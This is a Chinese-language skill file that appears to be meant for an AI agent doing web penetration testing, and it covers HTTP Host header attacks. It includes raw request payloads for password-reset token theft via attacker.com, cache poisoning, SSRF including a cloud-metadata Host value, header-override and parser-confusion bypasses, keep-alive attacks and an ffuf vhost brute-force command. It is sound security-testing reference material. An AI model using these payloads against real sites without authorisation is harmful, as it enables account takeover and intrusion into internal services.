---
name: http-host-header-attacks
description: >-
  HTTP Host 头攻击——应用用 Host 头生成 URL 时用。
category: web
layer: technique
tags: [technique, web, http, host, header]
---

# 技能：HTTP Host 头攻击 — 注入与路由滥用

> **加载判据**：涵盖用于密码重置投毒、缓存投毒、通过路由实现 SSRF 以及虚拟主机绕过的 Host 头注入。

## 1. 攻击面

Web 应用和基础设施使用 Host 头用于：

| 用途 | 利用方式 |
|---|---|
| URL 生成（密码重置链接、邮件链接） | 注入攻击者域名 → 用户点击指向攻击者的链接 |
| 虚拟主机路由 | 伪造 Host → 访问内部/管理 vhost |
| 缓存键组成部分 | 注入不同 Host → 对所有用户投毒缓存 |
| 反向代理路由 | Host 决定后端 → 对内部服务发起 SSRF |
| 访问控制决策 | 基于 Host 的 ACL 可被绕过 |
| 规范化 URL / SEO 重定向 | Host 注入 → 开放重定向 |
## 2. 密码重置投毒

最常见且影响最大的 Host 头攻击。

### 工作原理

```
1. 攻击者为 victim@target.com 请求密码重置
2. 攻击者在重置请求中修改 Host 头：
   POST /forgot-password HTTP/1.1
   Host: attacker.com    ← 已注入
   
   email=victim@target.com

3. 服务端使用 Host 头的值生成重置链接：
   "Click here to reset: https://attacker.com/reset?token=SECRET_TOKEN"

4. 受害者收到邮件，点击链接 → token 发送给攻击者
5. 攻击者用该 token 在真正的 target.com 上重置密码
```

### 测试

```http
POST /forgot-password HTTP/1.1
Host: attacker-collaborator.YOUR-OOB-DOMAIN.interactsh.com
Content-Type: application/x-www-form-urlencoded

email=victim@target.com
```

在 Burp Collaborator 中检查带有重置 token 的入站 HTTP 请求。

### 变体

- 有些应用会拼接：`Host: target.com.attacker.com` → 链接变为 `https://target.com.attacker.com/reset?token=xxx`
- 有些应用只使用端口部分：`Host: target.com:@attacker.com` → 在某些 URL 解析器中被解析为 `attacker.com`
## 3. 通过 Host 实现 Web 缓存投毒

```
1. 攻击者发送：
   GET / HTTP/1.1
   Host: attacker.com

2. 如果缓存以 URL 路径为键但不以 Host 头为键：
   → 响应被缓存，生成的链接/内容中包含 attacker.com

3. 后续请求 GET / 的用户收到被投毒的响应
   → 链接指向 attacker.com，脚本从 attacker.com 加载
```

**关键条件**：缓存不得把 Host 头纳入缓存键，但应用必须在响应体中使用 Host。

发送两个 Host 值不同的请求，检查第二个请求的响应中是否返回了第一个请求的 Host，以此进行测试。
## 4. 通过 Host 路由实现 SSRF

当反向代理使用 Host 头路由到后端时：

```
GET /api/internal HTTP/1.1
Host: internal-admin-panel.local

→ 反向代理把请求路由到 internal-admin-panel.local
→ 攻击者访问内部服务
```

常见于：
- 基于 `$host` 的 Nginx `proxy_pass`
- 带虚拟主机路由的 Apache `ProxyPass`
- Kubernetes Ingress 控制器
- 云负载均衡器
## 5. 虚拟主机绕过

许多服务器通过虚拟主机在同一 IP 上托管多个应用：

```
目标：  Host: www.target.com  → 公开站点
隐藏：  Host: admin.target.com → 管理后台（不在公共 DNS 中）
隐藏：  Host: staging.target.com → 预发布环境
隐藏：  Host: localhost → 服务器状态页
```

### 发现

```
1. 用常见 vhost 名称爆破 Host 头：
   ffuf -u http://TARGET_IP -H "Host: FUZZ.target.com" -w vhosts.txt

2. 尝试特殊值：
   Host: localhost
   Host: 127.0.0.1
   Host: admin
   Host: internal
   Host: intranet

3. 对比响应大小/内容以识别不同 vhost
```## 6. Host 被校验时的绕过技术

### 6.1 覆盖头

许多框架/代理对这些头的信任高于 Host 头：

| 头 | 信任它的框架 |
|---|---|
| `X-Forwarded-Host` | Symfony、Laravel、Django（当 `USE_X_FORWARDED_HOST=True`）、Rails（位于代理后） |
| `X-Host` | 某些自定义代理配置 |
| `X-Original-URL` | 带 URL Rewrite 模块的 IIS |
| `X-Rewrite-URL` | 带 URL Rewrite 模块的 IIS |
| `Forwarded: host=attacker.com` | 符合 RFC 7239 的代理 |
| `X-Forwarded-Server` | Apache mod_proxy |

同时测试所有头：

```http
GET /forgot-password HTTP/1.1
Host: target.com
X-Forwarded-Host: attacker.com
X-Host: attacker.com
X-Original-URL: /forgot-password
Forwarded: host=attacker.com
```

### 6.2 请求行中的绝对 URL

```http
GET http://attacker.com/path HTTP/1.1
Host: target.com
```

根据 HTTP/1.1 规范（RFC 7230）：如果请求行包含绝对 URI，Host 头应当被忽略。有些服务器遵循这一点，有些不遵循 —— 代理与后端之间的不一致造成了漏洞。

### 6.3 双 Host 头

```http
GET /path HTTP/1.1
Host: target.com
Host: attacker.com
```

行为因实现而异：
- 有些代理校验第一个 Host，应用使用第二个
- 有些服务器会拼接：`target.com, attacker.com`
- RFC 规定：如果两者不同，应返回 400。大多数服务器并不会这样做。

### 6.4 带端口/凭据的 Host

```http
Host: target.com:@attacker.com
Host: target.com:evil.com
Host: target.com#@attacker.com
Host: attacker.com%23@target.com
```

当存在凭据（`@`）或片段（`#`）时，URL 解析器提取"host"部分的方式可能不同。

### 6.5 尾部点

```http
Host: target.com.
```

DNS 认为 `target.com.` 与 `target.com` 相同（尾部点 = FQDN）。但 Host 校验可能不会剥离尾部点 → 在字符串比较中 `target.com. ≠ target.com` → 绕过白名单。

### 6.6 Tab / 空格注入

```http
Host: target.com\tattacker.com
Host: target.com attacker.com
```

某些解析器按空白字符切分；服务器可能使用 `attacker.com` 部分，而校验检查的是 `target.com` 部分。

### 6.7 包裹/封闭的值

```http
Host: "attacker.com"
Host: <attacker.com>
```

带引号或括号的值可能被应用剥离，但校验器不会。
## 7. 框架特有行为

| 框架 | Host 来源 | 坑点 |
|---|---|---|
| **PHP** | `$_SERVER['HTTP_HOST']`（原始头，可直接注入） | 只有在 `UseCanonicalName On` 时 `SERVER_NAME` 才更安全 |
| **Django** | `HttpRequest.get_host()` 优先检查 X-Forwarded-Host（若启用） | `USE_X_FORWARDED_HOST=True` 会绕过 `ALLOWED_HOSTS` |
| **Rails** | `request.host` 来自 Host 头；在代理后信任 `X-Forwarded-Host` | Rails 6+ 的 `HostAuthorization` 中间件可缓解 |
| **Node/Express** | `req.hostname` / `req.headers.host`；有 `trust proxy` 时使用 X-Forwarded-Host | 没有内置 Host 校验 |
## 8. 连接状态攻击

利用 HTTP keep-alive 的高级变体：

```
连接 1：
  请求 1：GET / HTTP/1.1    ← 合法 Host: target.com
              Host: target.com     → 代理校验、转发，并保持连接打开

  请求 2：GET /admin HTTP/1.1  ← 同一连接上的恶意 Host
              Host: evil.com       → 某些代理对后续请求跳过校验
                                     （它们在第一个请求时已校验过连接）
```

这适用于只在 keep-alive 连接的第一个请求上执行 Host 校验的代理。

### 测试

```
1. 使用 Burp Repeater 并设置 "Connection: keep-alive"
2. 先发送正常请求
3. 在同一连接上发送操纵了 Host 的请求
4. 检查第二个请求是否被区别处理
```## 9. Host 头攻击决策树

```
应用是否在响应/行为中使用 Host 头？
│
├── 测试直接 Host 注入
│   ├── 把 Host 改为攻击者域名 → 是否在响应中反射？
│   │   ├── 是 → 检查影响：
│   │   │   ├── 出现在密码重置邮件中？ → 密码重置投毒
│   │   │   ├── 出现在缓存响应中？ → Web 缓存投毒
│   │   │   ├── 出现在重定向中？ → 开放重定向
│   │   │   └── 出现在脚本/链接 URL 中？ → 通过 Host 实现 XSS
│   │   └── 否（400/403/不同响应） → Host 经过校验
│   │
│   └── Host 被校验？尝试绕过：
│       ├── X-Forwarded-Host 头
│       ├── X-Host / X-Original-URL / Forwarded 头
│       ├── 请求行中的绝对 URL
│       ├── 双 Host 头
│       ├── Host: target.com:@attacker.com（URL 解析器混淆）
│       ├── Host: target.com.（尾部点）
│       ├── Host 值中的 Tab/空格注入
│       └── 连接状态攻击（第一个请求合法，第二个恶意）
│
├── 测试虚拟主机枚举
│   ├── 对目标 IP 爆破 Host 值
│   ├── 尝试：localhost、admin、staging、internal、intranet
│   └── 对比不同 Host 值的响应大小
│
├── 测试通过 Host 路由实现 SSRF
│   ├── Host: 127.0.0.1 → 内部服务？
│   ├── Host: internal-hostname.local → 内部路由？
│   └── Host: 169.254.169.254 → 云元数据？
│
└── 未发现基于 Host 的行为
    └── 检查应用是否在服务端操作中使用 Host
        （邮件生成、webhook URL、API 回调）
```## 10. 技巧笔记 — AI 模型容易遗漏的点

1. **密码重置投毒不要求受害者已登录** —— 由你发起重置请求，受害者只需点击链接。token 会落到你的服务器上。
2. **X-Forwarded-Host 是最常遗漏的绕过**：多数 Host 校验只检查 `Host` 头，但框架在代理后往往默默优先使用 `X-Forwarded-Host`。
3. **双 Host 头在协议上合法但行为未定义**：RFC 规定应以 400 拒绝，但几乎没有服务器真的这么做。代理与应用之间的不一致就是漏洞。
4. **绝对 URI 按 RFC 会覆盖 Host**：`GET http://evil.com/path HTTP/1.1\nHost: target.com` —— 规范说应使用请求行中的 URI。但并非所有实现都一致。
5. **通过 Host 实现缓存投毒要求缓存把 Host 排除在键之外**：大多数 CDN 会把 Host 纳入缓存键，但自定义 Varnish/Nginx 缓存可能不会。也要用 `X-Forwarded-Host` 作为缓存键区分因素进行测试。
6. **连接状态攻击很少被测试**：自动化扫描器不会测试 keep-alive 行为。通过 Burp Repeater 的连接复用进行手工测试必不可少。
7. **DNS rebinding + Host 攻击**：如果你控制 DNS，把域名指向目标 IP → 你的域名解析到他们的服务器 → Host 头写的是你的域名，但请求打到他们的服务器。可用于绕过基于 IP 的访问控制。
